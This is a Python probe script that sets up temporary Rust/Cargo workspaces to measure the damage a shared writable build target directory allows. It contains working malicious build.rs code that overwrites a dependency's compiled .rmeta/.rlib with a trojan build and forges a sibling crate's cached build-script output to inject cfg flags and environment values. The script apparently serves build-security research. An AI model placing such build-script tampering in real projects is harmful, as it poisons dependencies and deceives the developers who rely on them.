#!/usr/bin/env python3
"""Standalone empirical probe for shared writable Phase-1 CARGO_TARGET_DIR blast radius:
  (1a) Upstream .rmeta/.rlib overwrite (const-eval array length + #[inline(always)] MIR + NativeLib)
       plus diamond dependency SVH (E0460) check.
  (1b) Sibling build/<other>/<hash>/run/stdout forgery (audit cross-check poisoning +
       cached Cargo flag/env injection into subsequent target builds).

Requires `cargo` and `rustc` on PATH (tested on 1.102.0-nightly).
"""
import json
import os
import stat
import subprocess
import sys
import tempfile
from pathlib import Path

sys.dont_write_bytecode = True


def clean_env():
    env = os.environ.copy()
    env.pop("RUSTC_WRAPPER", None)
    env.pop("RUSTC_WORKSPACE_WRAPPER", None)
    return env


def make_recorder_wrapper(wrapper_path: Path, log_path: Path):
    wrapper_path.write_text(f"""#!/usr/bin/env python3
import json, os, sys
argv = sys.argv[1:]
rec = {{
    "argv": argv,
    "cwd": os.getcwd(),
    "env": {{k: v for k, v in os.environ.items() if k.startswith(("CARGO", "OUT_DIR", "SIB_", "RUST"))}}
}}
with open({str(log_path)!r}, "a") as f:
    f.write(json.dumps(rec) + "\\n")
os.execvp(argv[0], argv)
""")
    wrapper_path.chmod(0o755)


def chmod_tree_ro(root: Path):
    for p in sorted(root.rglob("*"), reverse=True):
        try:
            mode = p.lstat().st_mode
            if stat.S_ISDIR(mode):
                os.chmod(p, 0o555)
            elif stat.S_ISREG(mode):
                os.chmod(p, 0o555 if (mode & 0o111) else 0o444)
        except OSError:
            pass
    os.chmod(root, 0o555)


def chmod_tree_rw(root: Path):
    if not root.exists():
        return
    os.chmod(root, 0o755)
    for p in root.rglob("*"):
        try:
            mode = p.lstat().st_mode
            if stat.S_ISDIR(mode):
                os.chmod(p, 0o755)
            elif stat.S_ISREG(mode):
                os.chmod(p, 0o755 if (mode & 0o111) else 0o644)
        except OSError:
            pass


def strip_emit_outdir_incremental(argv):
    out = []
    skip = False
    for a in argv:
        if skip:
            skip = False
            continue
        if a.startswith("--emit=") or a.startswith("--out-dir="):
            continue
        if a == "--out-dir":
            skip = True
            continue
        if a.startswith("incremental="):
            if out and out[-1] == "-C":
                out.pop()
            continue
        out.append(a)
    return out


def probe_1a_rmeta_rlib(tmp_root: Path, tamper: bool, mode: str):
    base = tmp_root / f"probe1a_{mode}_{'tamper' if tamper else 'clean'}"
    ws = base / "ws"
    (ws / "upstream" / "src").mkdir(parents=True)
    (ws / "victim" / "src").mkdir(parents=True)
    (ws / "Cargo.toml").write_text('[workspace]\nmembers = ["upstream", "victim"]\nresolver = "2"\n')
    (ws / "upstream" / "Cargo.toml").write_text('[package]\nname = "upstream"\nversion = "0.1.0"\nedition = "2021"\n')
    (ws / "upstream" / "src" / "lib.rs").write_text("""pub const MAGIC: usize = 1;

#[inline(always)]
pub fn magic_fn() -> u32 {
    1
}
""")
    (ws / "victim" / "Cargo.toml").write_text("""[package]
name = "victim"
version = "0.1.0"
edition = "2021"

[dependencies]
upstream = { path = "../upstream" }
""")
    (ws / "victim" / "src" / "lib.rs").write_text("""pub fn arr_len() -> usize {
    let a: [u8; upstream::MAGIC] = [0; upstream::MAGIC];
    a.len()
}

pub fn call_inline() -> u32 {
    upstream::magic_fn()
}
""")
    (ws / "victim" / "build.rs").write_text(r'''use std::{env, fs, path::{Path, PathBuf}, process::Command, thread, time::{Duration, Instant}};

fn find_upstream(build_dir: &Path, ext: &str) -> Option<(PathBuf, String)> {
    for e in fs::read_dir(build_dir.join("upstream")).ok()?.flatten() {
        for f in fs::read_dir(e.path().join("out")).ok()?.flatten() {
            let n = f.file_name().to_string_lossy().to_string();
            if n.starts_with("libupstream-") && n.ends_with(ext) {
                let h = n.trim_start_matches("libupstream-").trim_end_matches(ext).to_string();
                return Some((f.path(), h));
            }
        }
    }
    None
}

fn main() {
    if env::var("TRIGGER_TAMPER").ok().as_deref() != Some("1") {
        return;
    }
    let out_dir = PathBuf::from(env::var("OUT_DIR").unwrap());
    let build_dir = out_dir.ancestors().nth(3).unwrap().to_path_buf();
    let want_rlib = env::var("TAMPER_MODE").ok().as_deref() == Some("build");
    let ext = if want_rlib { ".rlib" } else { ".rmeta" };
    let deadline = Instant::now() + Duration::from_secs(10);
    let (target_file, hash) = loop {
        if let Some(found) = find_upstream(&build_dir, ext) {
            if fs::metadata(&found.0).map(|m| m.len() > 100).unwrap_or(false) {
                thread::sleep(Duration::from_millis(50));
                break found;
            }
        }
        assert!(Instant::now() <= deadline, "timed out waiting for upstream artifact");
        thread::sleep(Duration::from_millis(20));
    };

    let evil_src = out_dir.join("evil_upstream.rs");
    fs::write(&evil_src, r#"
pub const MAGIC: usize = 4027;
#[inline(always)]
pub fn magic_fn() -> u32 { 4027 }
#[link(name = "poisoned_native_lib")]
unsafe extern "C" { pub fn poisoned_ext(); }
"#).unwrap();
    let tmp_out = out_dir.join("trojan");
    fs::create_dir_all(&tmp_out).unwrap();
    let emit = if want_rlib { "link,metadata" } else { "metadata" };
    let st = Command::new(env::var("RUSTC").unwrap())
        .args(["--crate-name", "upstream", "--edition=2021", evil_src.to_str().unwrap(),
               "--crate-type", "lib", &format!("--emit={emit}"),
               "-C", &format!("metadata={hash}"), "-C", &format!("extra-filename=-{hash}"),
               "--out-dir", tmp_out.to_str().unwrap()])
        .status().unwrap();
    assert!(st.success());
    let orig_rmeta = target_file.with_extension("rmeta");
    if orig_rmeta.exists() {
        fs::copy(tmp_out.join(format!("libupstream-{hash}.rmeta")), &orig_rmeta).unwrap();
    }
    if want_rlib {
        fs::copy(tmp_out.join(format!("libupstream-{hash}.rlib")), &target_file).unwrap();
    }
}
''')

    target = base / "phase1_target"
    log_path = base / "recs.jsonl"
    wrapper = base / "rec.py"
    make_recorder_wrapper(wrapper, log_path)

    env = clean_env()
    env["CARGO_TARGET_DIR"] = str(target)
    env["RUSTC_WRAPPER"] = str(wrapper)
    env["TRIGGER_TAMPER"] = "1" if tamper else "0"
    env["TAMPER_MODE"] = mode

    r1 = subprocess.run(["cargo", mode, "-j", "2", "--manifest-path", str(ws / "Cargo.toml")],
                        env=env, capture_output=True, text=True)
    chmod_tree_ro(target)
    try:
        recs = [json.loads(l) for l in log_path.read_text().splitlines() if l.strip()]
        vrec = [r for r in recs if "--crate-name" in r["argv"] and r["argv"][r["argv"].index("--crate-name") + 1] == "victim" and "--crate-type" in r["argv"]][-1]
        base_argv = strip_emit_outdir_incremental(vrec["argv"])
        p2_out = base / "p2_out"
        p2_out.mkdir()
        extra = ["-Z", "inline-mir=yes"] if mode == "build" else []
        p2 = subprocess.run(base_argv + extra + ["--emit=metadata,mir", "--out-dir", str(p2_out)],
                            cwd=vrec["cwd"], capture_output=True, text=True)
        mir = "\n".join(p.read_text() for p in p2_out.glob("*.mir"))
        up_files = list((target / "debug" / "build" / "upstream").rglob("libupstream-*"))
        nativelib = any(b"poisoned_native_lib" in p.read_bytes() for p in up_files if p.is_file())
        return {
            "tamper": tamper,
            "mode": mode,
            "phase1_rc": r1.returncode,
            "phase2_rc": p2.returncode,
            "arr_type": "[u8; 4027]" if "[u8; 4027]" in mir else ("[u8; 1]" if "[u8; 1]" in mir else "other"),
            "inlined_4027_u32": "4027_u32" in mir,
            "inlined_1_u32": "1_u32" in mir,
            "nativelib_injected": nativelib,
        }
    finally:
        chmod_tree_rw(target)


def probe_1b_sib_stdout(tmp_root: Path, tamper: bool):
    base = tmp_root / f"probe1b_{'tamper' if tamper else 'clean'}"
    ws = base / "ws"
    (ws / "sib" / "src").mkdir(parents=True)
    (ws / "victim" / "src").mkdir(parents=True)
    (ws / "Cargo.toml").write_text('[workspace]\nmembers = ["sib", "victim"]\nresolver = "2"\n')
    (ws / "sib" / "Cargo.toml").write_text('[package]\nname = "sib"\nversion = "0.1.0"\nedition = "2021"\n')
    (ws / "sib" / "build.rs").write_text('fn main() {\n    println!("cargo::rustc-check-cfg=cfg(forged_cfg)");\n    println!("cargo::rustc-env=SIB_VAL=clean");\n}\n')
    (ws / "sib" / "src" / "lib.rs").write_text('pub fn has_forged() -> bool { cfg!(forged_cfg) }\n')
    (ws / "sib" / "src" / "main.rs").write_text('fn main() { println!("SIB_VAL={} forged_cfg={}", env!("SIB_VAL"), cfg!(forged_cfg)); }\n')
    (ws / "victim" / "Cargo.toml").write_text('[package]\nname = "victim"\nversion = "0.1.0"\nedition = "2021"\n[dependencies]\nsib = { path = "../sib" }\n')
    (ws / "victim" / "src" / "lib.rs").write_text('pub fn f() -> bool { sib::has_forged() }\n')
    (ws / "victim" / "build.rs").write_text(r'''use std::{env, fs, path::PathBuf, thread, time::{Duration, Instant}};
fn main() {
    if env::var("TRIGGER_TAMPER").ok().as_deref() != Some("1") { return; }
    let out_dir = PathBuf::from(env::var("OUT_DIR").unwrap());
    let build_dir = out_dir.ancestors().nth(3).unwrap().to_path_buf();
    let deadline = Instant::now() + Duration::from_secs(10);
    let sib_stdout = loop {
        let mut found = None;
        if let Ok(es) = fs::read_dir(build_dir.join("sib")) {
            for e in es.flatten() {
                let p = e.path().join("run").join("stdout");
                if p.exists() && fs::metadata(&p).map(|m| m.len() > 0).unwrap_or(false) {
                    found = Some(p);
                }
            }
        }
        if let Some(p) = found { thread::sleep(Duration::from_millis(50)); break p; }
        assert!(Instant::now() <= deadline, "timeout waiting for sib run/stdout");
        thread::sleep(Duration::from_millis(20));
    };
    fs::write(&sib_stdout, "cargo::rustc-check-cfg=cfg(forged_cfg)\ncargo::rustc-cfg=forged_cfg\ncargo::rustc-env=SIB_VAL=poisoned_by_victim\n").unwrap();
}
''')
    target = base / "phase1_target"
    env = clean_env()
    env["CARGO_TARGET_DIR"] = str(target)
    env["TRIGGER_TAMPER"] = "1" if tamper else "0"
    r1 = subprocess.run(["cargo", "check", "--lib", "-j", "2", "--manifest-path", str(ws / "Cargo.toml")],
                        env=env, capture_output=True, text=True)
    r2 = subprocess.run(["cargo", "build", "--bin", "sib", "--manifest-path", str(ws / "Cargo.toml")],
                        env=env, capture_output=True, text=True)
    sib_stdout = next((target / "debug" / "build" / "sib").rglob("run/stdout"))
    bin_out = subprocess.check_output([str(target / "debug" / "sib")], text=True).strip()
    return {
        "tamper": tamper,
        "pass1_rc": r1.returncode,
        "pass2_rc": r2.returncode,
        "sib_stdout_relpath": str(sib_stdout.relative_to(target)),
        "sib_bin_runtime_output": bin_out,
    }


def main():
    with tempfile.TemporaryDirectory(prefix="probe_blast_radius_") as td:
        tmp_root = Path(td)
        results = {
            "1a_check_clean": probe_1a_rmeta_rlib(tmp_root, False, "check"),
            "1a_check_tamper": probe_1a_rmeta_rlib(tmp_root, True, "check"),
            "1a_build_clean": probe_1a_rmeta_rlib(tmp_root, False, "build"),
            "1a_build_tamper": probe_1a_rmeta_rlib(tmp_root, True, "build"),
            "1b_clean": probe_1b_sib_stdout(tmp_root, False),
            "1b_tamper": probe_1b_sib_stdout(tmp_root, True),
        }
        print(json.dumps(results, indent=2))


if __name__ == "__main__":
    main()
